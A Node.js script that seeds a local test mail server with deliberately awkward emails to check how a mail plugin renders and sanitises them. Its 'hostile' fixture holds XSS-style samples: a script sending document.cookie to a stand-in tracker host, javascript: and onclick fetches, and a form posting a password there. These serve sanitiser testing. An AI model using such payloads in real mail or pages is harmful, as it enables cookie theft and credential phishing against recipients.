#!/usr/bin/env node
/**
 * Puts a set of deliberately awkward mails into the development GreenMail server, so that the mail
 * plugin can be looked at against the things real mail does rather than against three lines of text.
 *
 * ```
 * docker compose -f infra/docker-compose.test.yaml up -d     # if the targets are not up
 * node scripts/seed-mail.mjs                                 # sends to alice@note.test
 * ```
 *
 * The mails are chosen to exercise one thing each, and several of them are things the reader has to
 * get *right* rather than merely display:
 *
 * - a newsletter, which is a table-and-background layout that markdown cannot represent at all;
 * - an invoice, whose meaning is in the alignment of its columns;
 * - a mail carrying its own images inline as `cid:` parts, which must render with nothing fetched;
 * - a mail with remote images and a tracking pixel, which must render with nothing fetched *and* say
 *   so, until somebody asks — four pictures, a CSS background and a pixel, each labelled with what it
 *   would have been, so that loading them is visibly a different mail;
 * - a hostile mail — script tags, an `onclick`, a `javascript:` link, a CSS background pointing at a
 *   tracker — which must render as inert text and pixels;
 * - a plain-text mail, which has no HTML and must not pretend to;
 * - a three-deep thread of quoted replies, which is what threading and the preview line are for.
 *
 * It is idempotent in the only sense that matters here: every send carries a fresh `Message-ID`, so
 * running it twice puts two copies in the mailbox rather than corrupting one. Purge with the
 * GreenMail management API on 8081 if that becomes annoying.
 *
 * **Careful:** `docs/STATUS.md` notes that mirrored mail in the development database breaks three
 * search integration tests, which assert exact result sets. Delete the account before `npm run check`.
 */
import { createTransport } from "nodemailer";

const HOST = process.env.SEED_MAIL_HOST ?? "127.0.0.1";
const PORT = Number(process.env.SEED_MAIL_PORT ?? 3025);
const TO = process.env.SEED_MAIL_TO ?? "alice@note.test";

const transport = createTransport({
    host: HOST,
    port: PORT,
    secure: false,
    // GreenMail's declared users are `alice`/`bob`, not their addresses.
    auth: { user: "bob", pass: "bobpass" },
    tls: { rejectUnauthorized: false }
});

/** A tiny PNG, inline, so a `cid:` image renders with the network switched off. */
const LOGO = Buffer.from(
    "iVBORw0KGgoAAAANSUhEUgAAADAAAAAwCAYAAABXAvmHAAAAwElEQVR42u2ZwRGAIAwE6cQ+bMb+q9Dx4U8EkguSm7sZfkBu4QFJSpEkSbq17cc5OtIaXwIEYfw3kAjzUyBawR9554SA9JgaAeiZG26+phGA1powgC9ZAGrrppv3AMAhLAa8AFAIS3AEwNse004/CmAYwhoYBeC6BXRg5D7hp48EMN8CHcBKQwACEIAAEgLoIVvhIUv1F0r/G6XIB9JnZBQ5cfqqBEVdiKIyl742SlGdpugP0HRoKHpkNF1KSUquC1MG9ZnaHvBuAAAAAElFTkSuQmCC",
    "base64"
);

/** A PDF that is a real, openable one-page file, so the attachment viewer has something to show. */
const INVOICE_PDF = Buffer.from(
    "JVBERi0xLjQKMSAwIG9iago8PC9UeXBlL0NhdGFsb2cvUGFnZXMgMiAwIFI+PgplbmRvYmoKMiAwIG9iago8PC9UeXBlL1BhZ2VzL0tpZHNbMyAwIFJdL0NvdW50IDE+PgplbmRvYmoKMyAwIG9iago8PC9UeXBlL1BhZ2UvUGFyZW50IDIgMCBSL01lZGlhQm94WzAgMCAyMDAgMTAwXS9SZXNvdXJjZXM8PC9Gb250PDwvRjEgNCAwIFI+Pj4+L0NvbnRlbnRzIDUgMCBSPj4KZW5kb2JqCjQgMCBvYmoKPDwvVHlwZS9Gb250L1N1YnR5cGUvVHlwZTEvQmFzZUZvbnQvSGVsdmV0aWNhPj4KZW5kb2JqCjUgMCBvYmoKPDwvTGVuZ3RoIDQ0Pj4Kc3RyZWFtCkJUCi9GMSAxNCBUZgoyMCA1MCBUZAooSW52b2ljZSAyMDI2LTA4KSBUagpFVAplbmRzdHJlYW0KZW5kb2JqCnhyZWYKMCA2CjAwMDAwMDAwMDAgNjU1MzUgZiAKMDAwMDAwMDAxMCAwMDAwMCBuIAowMDAwMDAwMDU2IDAwMDAwIG4gCjAwMDAwMDAxMTEgMDAwMDAgbiAKMDAwMDAwMDIzNCAwMDAwMCBuIAowMDAwMDAwMzAxIDAwMDAwIG4gCnRyYWlsZXIKPDwvU2l6ZSA2L1Jvb3QgMSAwIFI+PgpzdGFydHhyZWYKMzk1CiUlRU9GCg==",
    "base64"
);

const now = Date.now();
/** Stable enough to thread on, unique enough to run twice. */
const id = (name) => `<${name}-${now}@note.test>`;

const newsletter = `
<div style="background:#f4f6f8;padding:24px 0;font-family:Helvetica,Arial,sans-serif">
  <table width="600" align="center" cellpadding="0" cellspacing="0" style="background:#ffffff;border-radius:8px;overflow:hidden">
    <tr>
      <td style="background:#1f3a5f;padding:20px 24px;color:#ffffff">
        <img src="cid:logo@note.test" width="32" height="32" alt="Logo" style="vertical-align:middle">
        <span style="font-size:20px;font-weight:bold;vertical-align:middle;margin-left:8px">Quokka Weekly</span>
      </td>
    </tr>
    <tr>
      <td style="padding:0">
        <img src="https://picsum.photos/id/1025/600/200" width="600" alt="This week's photograph" style="display:block">
      </td>
    </tr>
    <tr>
      <td style="padding:24px">
        <h1 style="margin:0 0 12px;font-size:22px;color:#1f3a5f">Three things happened this week</h1>
        <p style="margin:0 0 16px;color:#40506a;line-height:1.6">
          The migration finished ahead of the window, the new search index is live, and somebody
          finally fixed the coffee machine on the second floor.
        </p>
        <table width="100%" cellpadding="0" cellspacing="0">
          <tr>
            <td width="50%" valign="top" style="padding-right:12px">
              <h2 style="font-size:15px;margin:0 0 6px;color:#1f3a5f">Migration</h2>
              <p style="margin:0;color:#5a6b85;font-size:13px;line-height:1.5">
                Four hours under the estimate, no rollback, and the replica caught up before lunch.
              </p>
            </td>
            <td width="50%" valign="top" style="padding-left:12px">
              <h2 style="font-size:15px;margin:0 0 6px;color:#1f3a5f">Search</h2>
              <p style="margin:0;color:#5a6b85;font-size:13px;line-height:1.5">
                Now answering from the projection, which means results for documents nobody has opened.
              </p>
            </td>
          </tr>
        </table>
        <p style="margin:24px 0 0">
          <a href="https://example.test/newsletter/2026-33"
             style="background:#1f3a5f;color:#ffffff;padding:10px 18px;border-radius:4px;text-decoration:none;font-size:14px">
            Read the whole thing
          </a>
        </p>
      </td>
    </tr>
    <tr>
      <td style="padding:16px 24px;background:#eef1f5;color:#8494ab;font-size:12px">
        You are receiving this because you exist. <a href="https://example.test/unsubscribe" style="color:#8494ab">Unsubscribe</a>.
      </td>
    </tr>
  </table>
</div>
<img src="https://picsum.photos/id/1/1/1" width="1" height="1" alt="">
`;

const invoice = `
<div style="font-family:Georgia,serif;color:#222;max-width:640px">
  <h1 style="font-size:20px;border-bottom:2px solid #222;padding-bottom:8px">Invoice 2026-08-114</h1>
  <p style="color:#555">Services rendered in August 2026. Payable within 30 days.</p>
  <table cellpadding="8" cellspacing="0" style="width:100%;border-collapse:collapse;margin:16px 0">
    <thead>
      <tr style="background:#f0f0f0">
        <th align="left" style="border:1px solid #ccc">Description</th>
        <th align="right" style="border:1px solid #ccc">Hours</th>
        <th align="right" style="border:1px solid #ccc">Rate</th>
        <th align="right" style="border:1px solid #ccc">Amount</th>
      </tr>
    </thead>
    <tbody>
      <tr><td style="border:1px solid #ccc">Search index rebuild</td><td align="right" style="border:1px solid #ccc">12</td><td align="right" style="border:1px solid #ccc">€110</td><td align="right" style="border:1px solid #ccc">€1,320</td></tr>
      <tr><td style="border:1px solid #ccc">Migration window support</td><td align="right" style="border:1px solid #ccc">6</td><td align="right" style="border:1px solid #ccc">€110</td><td align="right" style="border:1px solid #ccc">€660</td></tr>
      <tr><td style="border:1px solid #ccc">On-call, week 33</td><td align="right" style="border:1px solid #ccc">4</td><td align="right" style="border:1px solid #ccc">€140</td><td align="right" style="border:1px solid #ccc">€560</td></tr>
      <tr style="font-weight:bold"><td colspan="3" align="right" style="border:1px solid #ccc">Total</td><td align="right" style="border:1px solid #ccc">€2,540</td></tr>
    </tbody>
  </table>
  <p style="font-size:13px;color:#666">The full invoice is attached as a PDF.</p>
</div>
`;

/** Everything a reader must refuse to act on, in one message. */
const hostile = `
<div style="font-family:sans-serif">
  <h2>Your account needs attention</h2>
  <script>document.title = "owned"; fetch("https://tracker.test/collect?c=" + document.cookie);</script>
  <p onclick="fetch('https://tracker.test/click')">This paragraph would like to be clicked.</p>
  <p>Here is a <a href="javascript:fetch('https://tracker.test/link')">link that is not a link</a>,
     and here is <a href="https://example.test/real">one that is</a>.</p>
  <div style="background:url('https://tracker.test/css-pixel.png');height:20px">A background that would phone home.</div>
  <style>.x { background: url("https://tracker.test/stylesheet-pixel.png"); }</style>
  <iframe src="https://tracker.test/frame"></iframe>
  <form action="https://tracker.test/post"><input name="password" type="password"><button>Send</button></form>
  <img src="https://picsum.photos/id/237/400/160" alt="A dog, from a remote host">
</div>
`;

/**
 * Nothing but remote images, which is the case worth having on its own.
 *
 * The newsletter above has a remote hero *and* an inline logo, so it always shows something and a
 * reader that quietly fetched everything would look almost right. Here every picture is on somebody
 * else's server — a wide photograph, a small portrait, a background, and a pixel that is only a pixel —
 * so the mail as it first opens must be **empty of images and say so**. Each one is labelled with what
 * it would be, so that pressing "Load images" is visibly a different mail from the one that arrived.
 *
 * Every URL is real and reachable on purpose: a blocked image that could never have loaded proves only
 * half of the rule, and a mail whose pictures stay outlines after you ask for them looks exactly like
 * a mail that is broken.
 */
const remoteImages = `
<div style="font-family:Helvetica,Arial,sans-serif;max-width:620px;color:#20303f">
  <h2 style="margin:0 0 4px">Photographs from the weekend</h2>
  <p style="margin:0 0 16px;color:#6b7c8f;font-size:13px">
    Four images, none of them attached. Until you say otherwise, this mail should show four outlines
    and no pictures — and the sender should learn nothing about whether it was opened.
  </p>

  <p style="margin:0 0 6px;font-size:13px;color:#6b7c8f">1. A wide photograph, 600×240:</p>
  <img src="https://picsum.photos/id/1039/600/240" width="600" height="240"
       alt="A waterfall, from a remote host" style="display:block;margin-bottom:18px">

  <p style="margin:0 0 6px;font-size:13px;color:#6b7c8f">2. A portrait beside text, the shape a signature takes:</p>
  <table cellpadding="0" cellspacing="0" style="margin-bottom:18px">
    <tr>
      <td style="padding-right:12px">
        <img src="https://picsum.photos/id/1005/96/96" width="96" height="96" alt="A portrait, from a remote host">
      </td>
      <td style="font-size:14px;line-height:1.5">
        The one beside this text is small, and a mail client that collapses a blocked image to nothing
        breaks the line it sits on.
      </td>
    </tr>
  </table>

  <p style="margin:0 0 6px;font-size:13px;color:#6b7c8f">3. A CSS background, which is a fetch with no <code>&lt;img&gt;</code> to block:</p>
  <div style="background:url('https://picsum.photos/id/1043/600/120') center/cover;height:120px;margin-bottom:18px;border:1px dashed #b4c2d0"></div>

  <p style="margin:0 0 6px;font-size:13px;color:#6b7c8f">4. A third one, so the bar counts past two:</p>
  <img src="https://picsum.photos/id/1050/400/160" width="400" height="160"
       alt="A harbour, from a remote host" style="display:block;margin-bottom:18px">

  <p style="font-size:13px;color:#6b7c8f;margin:0">
    There is also a tracking pixel below this line. It is the whole reason for the rule.
  </p>
</div>
<img src="https://picsum.photos/id/1/1/1?pixel=weekend" width="1" height="1" alt="">
`;

/**
 * A real invitation, for the mail → calendar pairing (§7.6, §7.9).
 *
 * Written the way Outlook and Thunderbird write one: a `text/calendar` part with `METHOD:REQUEST`, a
 * folded `DESCRIPTION`, and a `LOCATION` with an escaped comma in it. The dates are anchored to the
 * day the seeder runs, so the event lands in the month a person is looking at rather than in 2026.
 */
const inviteDay = new Date(now + 3 * 24 * 60 * 60 * 1000);
const stamp = (date, hour, minute) =>
    [
        date.getUTCFullYear(),
        `${date.getUTCMonth() + 1}`.padStart(2, "0"),
        `${date.getUTCDate()}`.padStart(2, "0"),
        "T",
        `${hour}`.padStart(2, "0"),
        `${minute}`.padStart(2, "0"),
        "00Z"
    ].join("");

const invitation = [
    "BEGIN:VCALENDAR",
    "PRODID:-//Note//seed//EN",
    "VERSION:2.0",
    "METHOD:REQUEST",
    "BEGIN:VEVENT",
    `UID:invite-${now}@note.test`,
    `DTSTAMP:${stamp(inviteDay, 8, 0)}`,
    `DTSTART:${stamp(inviteDay, 12, 0)}`,
    `DTEND:${stamp(inviteDay, 13, 30)}`,
    "SUMMARY:Projektbesprechung Export-Pipeline",
    "LOCATION:Raum 1.204\\, Universitätsstraße 38",
    "DESCRIPTION:Wir besprechen den Plan für die Export-Pipeline und die Termine",
    "  der nächsten Wochen.",
    "ORGANIZER;CN=Bob Fischer:mailto:bob@note.test",
    "ATTENDEE;CN=Alice Weber;RSVP=TRUE:mailto:alice@note.test",
    "END:VEVENT",
    "END:VCALENDAR"
].join("\r\n");

const messages = [
    {
        subject: "Einladung: Projektbesprechung Export-Pipeline",
        html: `<p>Hallo Alice,</p>
               <p>ich schlage <strong>Donnerstag</strong> vor — der Termin hängt als Einladung an.</p>
               <p>Viele Grüße<br>Bob</p>`,
        text: "Hallo Alice, ich schlage Donnerstag vor — der Termin hängt als Einladung an.",
        attachments: [
            {
                filename: "invite.ics",
                content: invitation,
                contentType: "text/calendar; charset=utf-8; method=REQUEST"
            }
        ],
        messageId: id("invitation")
    },
    {
        subject: "Photographs from the weekend (remote images, none loaded)",
        html: remoteImages,
        text: "Four photographs, all of them on somebody else's server. Nothing should be fetched until you ask.",
        messageId: id("remote-images")
    },
    {
        subject: "Quokka Weekly — three things happened this week",
        html: newsletter,
        text: "Three things happened this week: the migration finished early, search is live, and the coffee machine works.",
        attachments: [{ filename: "logo.png", content: LOGO, cid: "logo@note.test", contentType: "image/png" }],
        messageId: id("newsletter")
    },
    {
        subject: "Invoice 2026-08-114",
        html: invoice,
        text: "Invoice 2026-08-114. Total €2,540, payable within 30 days. The full invoice is attached.",
        attachments: [{ filename: "invoice-2026-08-114.pdf", content: INVOICE_PDF, contentType: "application/pdf" }],
        messageId: id("invoice")
    },
    {
        subject: "Your account needs attention",
        html: hostile,
        text: "Your account needs attention.",
        messageId: id("hostile")
    },
    {
        subject: "No HTML here, just the plan",
        text: [
            "Morning,",
            "",
            "Plan for Thursday, in the order we agreed:",
            "",
            "  1. drain the replica",
            "  2. snapshot",
            "  3. migrate",
            "  4. smoke test",
            "",
            "If step 3 runs past 14:00 we stop and roll back. No exceptions this time.",
            "",
            "-- ",
            "Bob"
        ].join("\n"),
        messageId: id("plaintext")
    }
];

/** A thread: each reply quotes the last, which is what the preview line has to see past. */
const threadRoot = id("thread-root");
const threadSecond = id("thread-second");
const thread = [
    {
        subject: "Rewriting the export pipeline",
        messageId: threadRoot,
        html: `<p>I want to take another run at the export pipeline before the release.</p>
               <p>The current one renders each container separately and stitches the PDFs, which is why
               page numbers restart. Doing it in one pass would fix that and be faster.</p>`,
        text: "I want to take another run at the export pipeline before the release."
    },
    {
        subject: "Re: Rewriting the export pipeline",
        messageId: threadSecond,
        inReplyTo: threadRoot,
        references: [threadRoot],
        html: `<p>Agreed, with one condition: the render service stays the only thing that owns a browser.</p>
               <blockquote style="border-left:2px solid #ccc;padding-left:10px;color:#666">
                 <p>The current one renders each container separately and stitches the PDFs, which is why
                 page numbers restart.</p>
               </blockquote>`,
        text: "Agreed, with one condition: the render service stays the only thing that owns a browser."
    },
    {
        subject: "Re: Rewriting the export pipeline",
        messageId: id("thread-third"),
        inReplyTo: threadSecond,
        references: [threadRoot, threadSecond],
        html: `<p>Fine by me. I'll write it up as an ADR first — there is a decision in here about who
               owns pagination that we should not make by accident.</p>
               <blockquote style="border-left:2px solid #ccc;padding-left:10px;color:#666">
                 <p>Agreed, with one condition: the render service stays the only thing that owns a browser.</p>
                 <blockquote style="border-left:2px solid #ccc;padding-left:10px">
                   <p>Doing it in one pass would fix that and be faster.</p>
                 </blockquote>
               </blockquote>`,
        text: "Fine by me. I'll write it up as an ADR first."
    }
];

async function main() {
    let sent = 0;
    // `SEED_MAIL_ONLY=remote` sends the one mail whose subject contains that word. Without it every
    // run adds all ten to the mailbox again, which is fine the first time and tiresome when the thing
    // being looked at is a single message.
    const only = process.env.SEED_MAIL_ONLY?.toLowerCase();
    const wanted = [...messages, ...thread].filter((message) => !only || message.subject.toLowerCase().includes(only));
    if (wanted.length === 0) {
        throw new Error(`no seeded mail has "${process.env.SEED_MAIL_ONLY}" in its subject`);
    }
    for (const message of wanted) {
        await transport.sendMail({
            from: '"Bob Fischer" <bob@note.test>',
            to: TO,
            ...message
        });
        sent += 1;
        console.log(`sent: ${message.subject}`);
    }
    transport.close();
    console.log(`\n${sent} messages delivered to ${TO} via ${HOST}:${PORT}.`);
    console.log("The mail service mirrors on its own within a minute, or press the refresh icon.");
}

await main();
